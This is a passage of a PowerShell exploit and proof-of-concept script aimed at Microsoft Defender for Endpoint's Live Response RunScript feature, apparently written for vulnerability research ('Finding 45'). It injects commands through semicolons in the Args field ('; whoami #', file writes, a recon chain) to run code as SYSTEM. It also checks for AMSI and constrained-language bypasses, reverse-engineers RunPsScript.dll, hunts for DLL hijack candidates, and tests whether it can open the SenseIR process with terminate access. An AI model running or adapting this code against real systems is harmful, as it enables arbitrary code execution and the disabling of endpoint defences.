    Run-B64Test -Id '3.09_squote' -Mid $MidPrimary -ValidatePattern 'SQUOTE_PASS' -Code "Write-Output 'SQUOTE_PASS'"
    Run-B64Test -Id '3.10_hash' -Mid $MidPrimary -ValidatePattern 'HASH_PASS' -Code '$x = "HASH_PASS # comment test"; Write-Output $x'
    Run-B64Test -Id '3.11_ampersand' -Mid $MidPrimary -ValidatePattern 'AMP_PASS' -Code "& { Write-Output 'AMP_PASS' }"

    # 3.12 â€" 30KB args (reliable boundary)
    Write-Host '[TEST] 3.12_args_30kb ...'
    Start-Sleep $Script:ExecDelay
    $bigCode = 'Write-Output "SIZE_PASS=TRUE"'
    $bigB64 = (B64 $bigCode) + ('A' * 30000)
    $paramArr30 = @(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$bigB64})
    $submit30 = Submit-LR -Mid $MidPrimary -Commands @(@{type='RunScript';params=$paramArr30}) -Comment '3.12_args_30kb'
    if ($submit30.Success) {
        $res30 = Get-Output -ActionId $submit30.Response.id
        $Script:Results['3.12_args_30kb'] = @{ Status = if ($res30.Output -match 'SIZE_PASS') {'PASS'} else {$res30.Status}; Output = 'SIZE=30KB_PASS'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  $($Script:Results['3.12_args_30kb'].Status)"
    } else {
        $Script:Results['3.12_args_30kb'] = @{ Status = 'SUBMIT_FAIL'; Output = $submit30.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }

    # 3.13 â€" 35KB args (timeout boundary)
    Write-Host '[TEST] 3.13_args_35kb ...'
    Start-Sleep $Script:ExecDelay
    $bigCode35 = 'Write-Output "SIZE35_PASS=TRUE"'
    $bigB6435 = (B64 $bigCode35) + ('B' * 35000)
    $paramArr35 = @(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$bigB6435})
    $submit35 = Submit-LR -Mid $MidPrimary -Commands @(@{type='RunScript';params=$paramArr35}) -Comment '3.13_args_35kb'
    if ($submit35.Success) {
        $res35 = Get-Output -ActionId $submit35.Response.id
        $Script:Results['3.13_args_35kb'] = @{ Status = $res35.Status; Output = "STATUS=$($res35.Status) (TIMEOUT=expected at boundary)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  $($res35.Status) (TIMEOUT expected at 35KB boundary)"
    } else {
        $Script:Results['3.13_args_35kb'] = @{ Status = 'REJECTED'; Output = $submit35.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  REJECTED (may be API-level size limit)"
    }
} else {
    for ($i = 1; $i -le 13; $i++) {
        $Script:Results["3.$('{0:D2}' -f $i)_args_fuzz"] = @{ Status = 'SKIP_NO_VEHICLE'; Output = 'No VehicleScript available'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 4 â€" SEMICOLON INJECTION: ZERO-UPLOAD CHAIN
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 4 â€" Semicolon Injection: Zero-Upload Chain'
Write-Host '============================================================'
Write-Host "Vehicle script: $Script:VehicleScript  Injection: $Script:InjectionVehicle"

# Helper: Two-step injection test â€" Step 1: inject via bare_vehicle.ps1, Step 2: read transcript via B64 executor
function Run-InjectionTest {
    param(
        [string]$Id,
        [string]$Mid,
        [string]$InjectionArgs,
        [string]$ValidatePattern
    )
    # Step 1: Submit injection via bare_vehicle.ps1 (no param block â€" ; breaks out)
    Write-Host "[TEST] ${Id} Step1: inject ..."
    Start-Sleep $Script:ExecDelay
    $paramArr = @(@{key='ScriptName';value=$Script:InjectionVehicle},@{key='Args';value=$InjectionArgs})
    $cmd = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $Mid -Commands @($cmd) -Comment "${Id}_inject"
    if (-not $submit.Success) {
        $Script:Results[$Id] = @{ Status = 'SUBMIT_FAIL'; Output = $submit.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  SUBMIT_FAIL: $($submit.Error)"
        return
    }
    # Wait for injection to complete
    $injActionId = $submit.Response.id
    $res = Get-Output -ActionId $injActionId
    Write-Host "  Step1 status: $($res.Status) actionId=$injActionId"

    # Step 2: Read the most recent transcript (age-based, not GUID-based — transcript GUID != action GUID)
    Write-Host "  ${Id} Step2: read transcript by age ..."
    Start-Sleep $Script:ExecDelay
    $trCode = @"
`$trDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
`$cutoff = (Get-Date).AddSeconds(-120)
`$recent = Get-ChildItem `$trDir -Filter 'PSScript_Transcript_*.txt' -EA SilentlyContinue | Where-Object { `$_.LastWriteTime -gt `$cutoff } | Sort-Object LastWriteTime -Descending
if (`$recent.Count -gt 1) {
    `$target = `$recent[1]
    `$content = Get-Content `$target.FullName -Raw -EA SilentlyContinue
    Write-Output "TRANSCRIPT_AGE_FOUND=TRUE FILE=`$(`$target.Name)"
    `$lines = `$content -split [char]10
    `$payload = (`$lines | Select-Object -Skip 15) -join [char]10
    Write-Output `$payload.Substring(0, [Math]::Min(2500, `$payload.Length))
} else {
    Write-Output "TRANSCRIPT_AGE_NOT_FOUND RECENT_COUNT=`$(`$recent.Count)"
    `$recent | ForEach-Object { Write-Output "AVAIL=`$(`$_.Name) AGE=`$([Math]::Round(((Get-Date)-`$_.LastWriteTime).TotalSeconds))s" }
}
"@
    $trB64 = B64 $trCode
    $trParams = @(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$trB64})
    $trCmd = @{ type = 'RunScript'; params = $trParams }
    $trSubmit = Submit-LR -Mid $Mid -Commands @($trCmd) -Comment "${Id}_transcript"
    if (-not $trSubmit.Success) {
        $Script:Results[$Id] = @{ Status = 'TRANSCRIPT_FAIL'; Output = "Injection=$($res.Status) TranscriptSubmit=$($trSubmit.Error)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  TRANSCRIPT_FAIL"
        return
    }
    $trRes = Get-Output -ActionId $trSubmit.Response.id
    $fullOutput = $trRes.Output

    $status = if ($ValidatePattern -and $fullOutput -match 'TRANSCRIPT_AGE_FOUND' -and $fullOutput -match $ValidatePattern) { 'PASS' }
              elseif ($fullOutput -match 'TRANSCRIPT_AGE_NOT_FOUND') { 'FAIL_TRANSCRIPT_NOT_FOUND' }
              elseif ($trRes.Status -eq 'TIMEOUT') { 'TIMEOUT' }
              elseif ($ValidatePattern) { 'FAIL_NO_MATCH' }
              else { $trRes.Status }

    $Script:Results[$Id] = @{ Status = $status; Output = $fullOutput.Substring(0, [Math]::Min(4000, $fullOutput.Length)); ActionStatus = $trRes.Status; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $status | $($fullOutput.Substring(0,[Math]::Min(200,$fullOutput.Length)))"
}

if ($Script:VehicleScript -and $Script:InjectionVehicle) {
    # 4.01 â€" Basic injection (CRITICAL FINDING 45 core proof)
    Run-InjectionTest -Id '4.01_semi_whoami' -Mid $MidPrimary `
        -InjectionArgs '; whoami #' `
        -ValidatePattern 'nt authority\\system|system'

    # 4.02 â€" Multi-command injection
    Run-InjectionTest -Id '4.02_semi_multi' -Mid $MidPrimary `
        -InjectionArgs '; whoami; hostname; Write-Output MULTI_DONE #' `
        -ValidatePattern 'nt authority\\system|MULTI_DONE'

    # 4.03 â€" File write via injection
    Run-InjectionTest -Id '4.03_semi_filewrite' -Mid $MidPrimary `
        -InjectionArgs ("; 'INJECTION_PROOF' | Out-File $Script:ProofFile -Force; Write-Output INJECTION_MARKER #") `
        -ValidatePattern 'INJECTION_PROOF|INJECTION_MARKER'

    # 4.04 â€" Verify file write (GetFile)
    Write-Host '[TEST] 4.04_verify_filewrite ...'
    Start-Sleep $Script:ExecDelay
    $paramGet = @(@{key='Path';value=$Script:ProofFile})
    $submitGet = Submit-LR -Mid $MidPrimary -Commands @(@{type='GetFile';params=$paramGet}) -Comment '4.04_verify_filewrite'
    if ($submitGet.Success) {
        $resGet = Get-Output -ActionId $submitGet.Response.id
        $fileExists = $resGet.Output -match 'INJECTION_PROOF|Succeeded' -or $resGet.Status -eq 'Succeeded'
        $Script:Results['4.04_verify_filewrite'] = @{ Status = if ($fileExists) {'PASS'} else {'FAIL'}; Output = "FILE_EXISTS=$fileExists STATUS=$($resGet.Status)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  $(if ($fileExists) {'PASS'} else {'FAIL'}) | FILE_EXISTS=$fileExists"
    } else {
        $Script:Results['4.04_verify_filewrite'] = @{ Status = 'SUBMIT_FAIL'; Output = $submitGet.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }

    # 4.05 â€" IEX injection (arbitrary code, zero upload)
    Run-InjectionTest -Id '4.05_semi_iex' -Mid $MidPrimary `
        -InjectionArgs '; Write-Output "IEX_USER=$(whoami)"; Write-Output "IEX_HOST=$env:COMPUTERNAME"; Write-Output "IEX_LANGMODE=$($ExecutionContext.SessionState.LanguageMode)" #' `
        -ValidatePattern 'IEX_USER=|nt authority|system'

    # 4.06 â€" Variable capture
    Run-InjectionTest -Id '4.06_semi_variable' -Mid $MidPrimary `
        -InjectionArgs '; $ctx = whoami; Write-Output "CAPTURED=$ctx" #' `
        -ValidatePattern 'CAPTURED=|system'

    # 4.07 â€" Pipe injection variant
    Run-InjectionTest -Id '4.07_pipe_inject' -Mid $MidPrimary `
        -InjectionArgs '| Out-Null; Write-Output PIPE_INJECT_PASS #' `
        -ValidatePattern 'PIPE_INJECT_PASS'

    # 4.08 â€" Full zero-upload recon chain
    Run-InjectionTest -Id '4.08_zero_upload_recon' -Mid $MidPrimary `
        -InjectionArgs '; Write-Output "==RECON_START=="; Write-Output "USER=$(whoami)"; Write-Output "HOST=$env:COMPUTERNAME"; Write-Output "LANGMODE=$($ExecutionContext.SessionState.LanguageMode)"; Write-Output "==RECON_END==" #' `
        -ValidatePattern 'RECON_START|RECON_END|system'
} else {
    for ($i = 1; $i -le 8; $i++) {
        $Script:Results["4.$('{0:D2}' -f $i)_injection"] = @{ Status = 'SKIP_NO_VEHICLE'; Output = 'Requires both VehicleScript and InjectionVehicle'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 5 â€" SANDBOX BYPASS CONFIRMATION
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 5 â€" Sandbox Bypass Confirmation'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 5.01 â€" LanguageMode must be FullLanguage (CLM bypass confirmed)
    Run-B64Test -Id '5.01_langmode_full' -Mid $MidPrimary -ValidatePattern 'FullLanguage' -Code 'Write-Output "LANGMODE=$($ExecutionContext.SessionState.LanguageMode)"'

    # 5.02 â€" AMSI not loaded (zero AMSI â€" no scan, no bypass needed)
    Run-B64Test -Id '5.02_amsi_not_loaded' -Mid $MidPrimary -ValidatePattern 'AMSI_NOT_LOADED=TRUE|amsi' -Code '[System.AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.FullName -match "amsi" } | ForEach-Object { "AMSI_LOADED=$($_.FullName)" }; if (-not ([System.AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.FullName -match "amsi" })) { Write-Output "AMSI_NOT_LOADED=TRUE" }'

    # 5.03 â€" ExecutionPolicy is Bypass
    Run-B64Test -Id '5.03_execpol_bypass' -Mid $MidPrimary -ValidatePattern 'Bypass' -Code 'Write-Output "EXECPOL=$(Get-ExecutionPolicy)"'

    # 5.04 â€" CLM external override ignored (wrapper hardcodes FullLanguage)
    Run-B64Test -Id '5.04_clm_override_ignored' -Mid $MidPrimary -ValidatePattern 'FullLanguage' -Code '[System.Environment]::SetEnvironmentVariable("__PSLockdownPolicy","4","Process"); Write-Output "SET_CLM_ATTEMPT=DONE"; Write-Output "LANGMODE_AFTER=$($ExecutionContext.SessionState.LanguageMode)"'

    # 5.05 â€" ConstrainedLanguageMode registry flag UNIMPLEMENTED
    Run-B64Test -Id '5.05_clm_flag_unimplemented' -Mid $MidPrimary -ValidatePattern 'CLM_FLAG=|NOT_FOUND' -Code '$path="HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SenseIR\Capabilities"; try { $v=Get-ItemPropertyValue $path "ConstrainedLanguageMode" -EA Stop; Write-Output "CLM_FLAG=$v" } catch { Write-Output "CLM_FLAG=NOT_FOUND" }; $path2="HKLM:\SOFTWARE\Policies\Microsoft\Windows Advanced Threat Protection"; try { $all=(Get-ItemProperty $path2 -EA Stop); Write-Output "ATP_POLICY_KEYS=$($all.PSObject.Properties.Name -join ",")" } catch { Write-Output "ATP_POLICY=NOT_FOUND" }'

    # 5.06 â€" RunPSScriptShouldVerifySubject flag UNIMPLEMENTED
    Run-B64Test -Id '5.06_sig_flag_unimplemented' -Mid $MidPrimary -ValidatePattern '.' -Code '$capPath="HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection"; Get-ChildItem $capPath -Recurse -EA SilentlyContinue | ForEach-Object { try { Get-ItemProperty $_.PSPath -EA Stop | Select-Object * } catch {} } | Out-String | ForEach-Object { Write-Output $_ }'

    # 5.07 â€" Extension bypass (.py file executes as PowerShell)
    # Submit a .py file with PS code â€" if it executes, extension check absent
    Write-Host '[TEST] 5.07_extension_bypass ...'
    Start-Sleep $Script:ExecDelay
    $r507 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='probe_context.py'} -Comment '5.07_extension_bypass'
    $bypassStatus = if ($r507.HttpStatus -eq 201) { 'EXTENSION_ACCEPTED_201' } else { "REJECTED_$($r507.HttpStatus)" }
    $Script:Results['5.07_extension_bypass'] = @{ Status = $bypassStatus; HttpStatus = $r507.HttpStatus; Note = '201=extension bypass confirmed, 400=blocked'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $bypassStatus (201=bypass confirmed)"

    # 5.08 â€" Signed script modification (ExecutionPolicy Bypass neutralizes Authenticode)
    Run-B64Test -Id '5.08_sig_bypass' -Mid $MidPrimary -ValidatePattern 'SIG_BEFORE=|DC_SCRIPTS' -Code '$dcPath = (Get-ChildItem "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection" -Filter "*.ps1" -Recurse -EA SilentlyContinue | Select-Object -First 1).FullName; if ($dcPath) { $sigBefore = (Get-AuthenticodeSignature $dcPath).Status; Write-Output "SIG_BEFORE=$sigBefore"; Write-Output "SIG_ENFORCED_CHECK=ExecutionPolicy=$(Get-ExecutionPolicy)" } else { Write-Output "DC_SCRIPTS_NOT_FOUND" }'
} else {
    for ($i = 1; $i -le 8; $i++) {
        $Script:Results["5.$('{0:D2}' -f $i)_sandbox"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 6 â€" DLL RE INTERNALS
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 6 â€" DLL RE Internals'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 6.01 â€" Wrapper template (FullLanguage + Bypass hardcoded)
    Run-B64Test -Id '6.01_wrapper_template' -Mid $MidPrimary -ValidatePattern 'WRAPPER_FULLLANGUAGE=|DLL_PATH' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $utf16 = [Text.Encoding]::Unicode.GetString($bytes)
    $fl = if ($utf16 -match "FullLanguage") {"FOUND"} else {"NOT_FOUND"}
    $byp = if ($utf16 -match "ExecutionPolicy.*Bypass|Bypass.*ExecutionPolicy") {"FOUND"} else {"NOT_FOUND"}
    Write-Output "WRAPPER_FULLLANGUAGE=$fl"
    Write-Output "WRAPPER_BYPASS=$byp"
    # Extract surrounding context
    $idx = $utf16.IndexOf("FullLanguage")
    if ($idx -ge 0) {
        $ctx = $utf16.Substring([Math]::Max(0,$idx-50), [Math]::Min(150, $utf16.Length-[Math]::Max(0,$idx-50)))
        $ctx = $ctx -replace '[^\x20-\x7e]', '.'
        Write-Output "WRAPPER_CTX=$($ctx.Substring(0,[Math]::Min(100,$ctx.Length)))"
    }
} else { Write-Output "DLL_PATH_NOT_FOUND" }
'@

    # 6.02 â€" AMSI import table (AmsiScanBuffer absent)
    Run-B64Test -Id '6.02_amsi_import_absent' -Mid $MidPrimary -ValidatePattern 'AMSI_IMPORT=|DLL_NOT' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $bytes = [IO.File]::ReadAllBytes($dll); $str = [Text.Encoding]::ASCII.GetString($bytes); $amsi = if ($str -match "AmsiScanBuffer") {"PRESENT"} else {"ABSENT"}; Write-Output "AMSI_IMPORT=$amsi"; $ca = if ($str -match "CreateProcessA") {"FOUND"} else {"NOT_FOUND"}; Write-Output "CreateProcessA=$ca" } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.03 â€" No PS escaping / sanitization regex in DLL
    Run-B64Test -Id '6.03_no_sanitize_regex' -Mid $MidPrimary -ValidatePattern 'SANITIZE_PATTERN=|DLL_NOT' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $bytes = [IO.File]::ReadAllBytes($dll); $str = [Text.Encoding]::ASCII.GetString($bytes); $esc = if ($str -match "EscapeArg|SanitizeArg|Replace.*semicolon") {"FOUND"} else {"NOT_FOUND"}; Write-Output "SANITIZE_PATTERN=$esc"; $noProfile = if ($str -match "NoProfile") {"FOUND"} else {"NOT_FOUND"}; Write-Output "NO_PROFILE_FLAG=$noProfile" } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.04 â€" PE security flags (CFG/ASLR/DEP â€" present but irrelevant to PS-level attack)
    Run-B64Test -Id '6.04_pe_info' -Mid $MidPrimary -ValidatePattern 'DLL_SIZE=|DLL_VER=|DLL_NOT' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $size = (Get-Item $dll).Length; Write-Output "DLL_SIZE=$size"; $ver = (Get-Item $dll).VersionInfo.FileVersion; Write-Output "DLL_VER=$ver"; $hash = (Get-FileHash $dll -Algorithm SHA256).Hash; Write-Output "DLL_SHA256=$hash" } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.05 â€" Capability registry full dump
    Run-B64Test -Id '6.05_capability_registry' -Mid $MidPrimary -ValidatePattern '.' -Code '$base = "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection"; function Dump-Key($p) { try { $props = Get-ItemProperty $p -EA Stop; $props.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } | ForEach-Object { Write-Output "$p\$($_.Name) = $($_.Value)" } } catch {} }; Get-ChildItem $base -Recurse -EA SilentlyContinue | ForEach-Object { Dump-Key $_.PSPath }'

    # 6.06 â€" SenseIR executable version + path
    Run-B64Test -Id '6.06_senseir_version' -Mid $MidPrimary -ValidatePattern 'SenseIR|MSSense|VER=' -Code '$paths = @("C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe","C:\Program Files\Windows Defender Advanced Threat Protection\MSSense.exe"); foreach ($p in $paths) { if (Test-Path $p) { $v=(Get-Item $p).VersionInfo; Write-Output "FILE=$(Split-Path $p -Leaf) VER=$($v.FileVersion) PROD=$($v.ProductVersion)" } }'

    # 6.07 â€" DLL exports and version info
    Run-B64Test -Id '6.07_dll_exports' -Mid $MidPrimary -ValidatePattern 'DLL_VER=|DLL_NOT_FOUND' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $v=(Get-Item $dll).VersionInfo; Write-Output "DLL_VER=$($v.FileVersion)"; Write-Output "DLL_PROD=$($v.ProductName)"; Write-Output "DLL_DESC=$($v.FileDescription)"; $bytes=[IO.File]::ReadAllBytes($dll); $asc=[Text.Encoding]::ASCII.GetString($bytes); $exports = [regex]::Matches($asc, "(?<![^\x20-\x7e])[A-Z][a-zA-Z]{4,30}(?=\x00)") | Select-Object -ExpandProperty Value | Sort-Object -Unique | Select-Object -First 20; $exports | ForEach-Object { Write-Output "EXPORT=$_" } } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.08 â€" SenseIR ETW GUIDs (from DLL strings)
    Run-B64Test -Id '6.08_etw_guids' -Mid $MidPrimary -ValidatePattern 'ETW_GUID=|SENSEIR_GUID=|DLL_NOT_FOUND' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $bytes=[IO.File]::ReadAllBytes($dll); $asc=[Text.Encoding]::ASCII.GetString($bytes); $guids=[regex]::Matches($asc,"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}") | Select-Object -ExpandProperty Value | Sort-Object -Unique; $guids | ForEach-Object { Write-Output "ETW_GUID=$_" } } else { Write-Output "DLL_NOT_FOUND" }; $senseIRPath = "C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe"; if (Test-Path $senseIRPath) { $bytes2=[IO.File]::ReadAllBytes($senseIRPath); $asc2=[Text.Encoding]::ASCII.GetString($bytes2); $guids2=[regex]::Matches($asc2,"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}") | Select-Object -ExpandProperty Value | Sort-Object -Unique | Select-Object -First 10; $guids2 | ForEach-Object { Write-Output "SENSEIR_GUID=$_" } }'

    # 6.09 â€" Hash check string in DLL but bypassed (Finding 45 root cause evidence)
    Run-B64Test -Id '6.09_hash_check_bypassed' -Mid $MidPrimary -ValidatePattern 'HASH_CHECK_STRING=|DLL_NOT_FOUND' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $bytes=[IO.File]::ReadAllBytes($dll); $asc=[Text.Encoding]::ASCII.GetString($bytes); $hashCheck = if ($asc -match "HashMismatch|VerifyHash|CheckHash|ScriptHash") { "HASH_CHECK_STRING=FOUND" } else { "HASH_CHECK_STRING=NOT_FOUND" }; Write-Output $hashCheck; $bypassStr = if ($asc -match "Bypass") { "BYPASS_STRING=FOUND" } else { "BYPASS_STRING=NOT_FOUND" }; Write-Output $bypassStr; Write-Output "CONCLUSION=$(if ($asc -match ''HashMismatch|VerifyHash'' -and $asc -match ''Bypass'') { ''HASH_CHECK_EXISTS_BUT_BYPASS_HARDCODED_NEUTRALIZES_IT'' } else { ''N_A'' })" } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.10 â€" DLL hijack candidates (writable ATP dir)
    Run-B64Test -Id '6.10_dll_hijack_candidates' -Mid $MidPrimary -ValidatePattern 'TOTAL_DLLS=|ATP_DIR_WRITE=' -Code '$atpDir = "C:\Program Files\Windows Defender Advanced Threat Protection"; $dlls = Get-ChildItem $atpDir -Filter "*.dll" -EA SilentlyContinue; $writable = $dlls | Where-Object { try { $s = [IO.File]::OpenWrite($_.FullName); $s.Close(); $true } catch { $false } }; Write-Output "TOTAL_DLLS=$($dlls.Count)"; Write-Output "WRITABLE_DLLS=$($writable.Count)"; $writable | Select-Object -First 5 | ForEach-Object { Write-Output "HIJACK_CANDIDATE=$($_.Name)" }; $dir_writable = try { $t=Join-Path $atpDir "test_$([Guid]::NewGuid().ToString().Substring(0,4)).tmp"; [IO.File]::WriteAllText($t,"t"); Remove-Item $t; "ATP_DIR_WRITE=True" } catch { "ATP_DIR_WRITE=False" }; Write-Output $dir_writable'

    # 6.11 — UTF-16 strings from DLL
    Run-B64Test -Id '6.11_utf16_strings' -Mid $MidPrimary -ValidatePattern 'UTF16_STRINGS=|UTF16_COUNT=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $utf16 = [Text.Encoding]::Unicode.GetString($bytes)
    $interesting = [regex]::Matches($utf16, '(?:powershell|cmd\.exe|CreateProcess|AmsiScan|FullLanguage|Bypass|ExecutionPolicy|NonInteractive|NoProfile|WindowStyle)') | Select-Object -ExpandProperty Value | Sort-Object -Unique
    Write-Output "UTF16_COUNT=$($interesting.Count)"
    $interesting | ForEach-Object { Write-Output "UTF16_STRINGS=$_" }
} else { Write-Output "DLL_NOT_FOUND" }
'@

    # 6.12 — URL endpoints from DLL
    Run-B64Test -Id '6.12_url_endpoints' -Mid $MidPrimary -ValidatePattern 'URL=|API=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $asc = [Text.Encoding]::ASCII.GetString($bytes)
    $urls = [regex]::Matches($asc, 'https?://[^\x00-\x1f\x7f]+') | Select-Object -ExpandProperty Value | Sort-Object -Unique | Select-Object -First 10
    $urls | ForEach-Object { Write-Output "URL=$_" }
    $api = [regex]::Matches($asc, '(?:CnC|cnc|api|endpoint|command)') | Select-Object -ExpandProperty Value | Sort-Object -Unique
    Write-Output "API=$($api -join ',')"
} else { Write-Output "DLL_NOT_FOUND" }
'@

    # 6.13 — SenseIR process access mask
    Run-B64Test -Id '6.13_senseir_access' -Mid $MidPrimary -ValidatePattern 'SENSEIR_PID=|ACCESS=' -Code @'
$sir = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($sir) {
    Write-Output "SENSEIR_PID=$($sir.Id)"
    $sig = @"
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
[DllImport("kernel32.dll")]
public static extern bool CloseHandle(IntPtr hObject);
"@
    $k = Add-Type -MemberDefinition $sig -Name "ProcAccess" -Namespace "LaraC2" -PassThru
    $masks = @{TERMINATE=0x1;QUERY_LIMITED=0x1000;SUSPEND_RESUME=0x0800;VM_READ=0x10;ALL_ACCESS=0x1FFFFF}
    foreach ($m in $masks.GetEnumerator()) {
        $h = [LaraC2.ProcAccess]::OpenProcess($m.Value, $false, $sir.Id)
        $err = [Runtime.InteropServices.Marshal]::GetLastWin32Error()
        $granted = $h -ne [IntPtr]::Zero
        if ($granted) { [LaraC2.ProcAccess]::CloseHandle($h) | Out-Null }
        Write-Output "ACCESS=$($m.Key) (0x$($m.Value.ToString('X')))|$(if($granted){'GRANTED'}else{"DENIED (err=$err)"})"
    }
} else { Write-Output "SENSEIR_NOT_FOUND" }
Write-Output "USER=$(whoami)"
'@

    # 6.14 — Args sanitization proof
    Run-B64Test -Id '6.14_args_sanitization' -Mid $MidPrimary -ValidatePattern 'SANITIZE=|NO_PS_ESCAPING=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $asc = [Text.Encoding]::ASCII.GetString($bytes)
    foreach ($pat in @('escape','encode','replace','sanitize','scrub','filter','validate')) {
        $m = [regex]::Matches($asc, $pat, 'IgnoreCase')
        if ($m.Count -gt 0) { Write-Output "SANITIZE=$pat ($($m.Count) matches)" }
    }
    $hasEscape = $asc -match 'EscapeArg|SanitizeArg|FilterArg'
    Write-Output "NO_PS_ESCAPING=$(-not $hasEscape)"
} else { Write-Output "DLL_NOT_FOUND" }
'@

    # 6.15 — Hosting model / root cause
    Run-B64Test -Id '6.15_hosting_model' -Mid $MidPrimary -ValidatePattern 'MODEL=|PROC=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $asc = [Text.Encoding]::ASCII.GetString($bytes)
    $clr = if ($asc -match 'mscoree\.dll') {"FOUND"} else {"NOT_FOUND"}
    $createProc = if ($asc -match 'CreateProcessA') {"FOUND"} else {"NOT_FOUND"}
    $psExe = if ($asc -match 'powershell\.exe') {"FOUND"} else {"NOT_FOUND"}
    Write-Output "CLR=$clr"
    Write-Output "PROC=CreateProcessA=$createProc"
    Write-Output "PROC=powershell.exe=$psExe"
    Write-Output "MODEL=$(if($createProc -eq 'FOUND'){'PROCESS_SPAWN'}else{'IN_PROCESS'})"
    Write-Output "ARGS_ROOT_CAUSE=Native_string_concat_no_PS_escaping"
} else { Write-Output "DLL_NOT_FOUND" }
Write-Output "USER=$(whoami)"
'@

} else {
    for ($i = 1; $i -le 15; $i++) {
        $Script:Results["6.$('{0:D2}' -f $i)_dll"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 10 â€" TRANSCRIPT RE & ABUSE
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host "SECTION 10 -- Transcript RE & Abuse"
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 10.01 â€" Transcript path discovery
